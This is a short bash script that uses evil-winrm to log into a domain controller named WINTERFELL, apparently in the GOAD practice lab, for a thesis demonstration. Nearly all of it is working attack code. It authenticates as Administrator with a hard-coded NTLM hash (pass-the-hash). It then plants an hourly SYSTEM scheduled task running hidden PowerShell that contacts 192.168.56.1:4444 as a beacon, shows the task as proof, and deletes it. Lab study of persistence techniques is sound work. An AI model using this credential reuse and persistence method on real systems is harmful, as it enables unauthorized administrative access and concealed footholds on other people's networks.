#!/usr/bin/env bash
# Create a persistent scheduled task on WINTERFELL (north DC), screenshot
# the task definition, then delete it. Demonstrates persistence mechanism.

evil-winrm -i winterfell.north.sevenkingdoms.local \
  -u Administrator -H dbd13e1c4e338284ac4e9874f7de6ef4 <<'PS_EOF'
$TaskName = "GOAD_THESIS_BEACON"
Write-Host "[*] STEP 1 - Create scheduled task '$TaskName' (runs powershell every hour)"
schtasks /create /tn $TaskName /tr "powershell.exe -nop -w hidden -c `"Test-NetConnection 192.168.56.1 -Port 4444`"" /sc HOURLY /ru SYSTEM /f
Write-Host ""
Write-Host "[*] STEP 2 - Show task definition (proof it's planted)"
schtasks /query /tn $TaskName /v /fo LIST | Select-String -Pattern 'TaskName|Status|Task To Run|Run As User|Schedule Type|Next Run Time|Author'
Write-Host ""
Write-Host "[*] STEP 3 - Confirm task exists in the task list"
Get-ScheduledTask -TaskName $TaskName | Select TaskName, State, Author, Description | Format-Table -AutoSize
Write-Host ""
Write-Host "[*] STEP 4 - CLEANUP: delete the task"
schtasks /delete /tn $TaskName /f
Write-Host ""
Write-Host "[*] STEP 5 - Confirm cleanup"
Get-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue
if (-not (Get-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue)) { Write-Host "[+] Task $TaskName has been removed cleanly." }
exit
PS_EOF
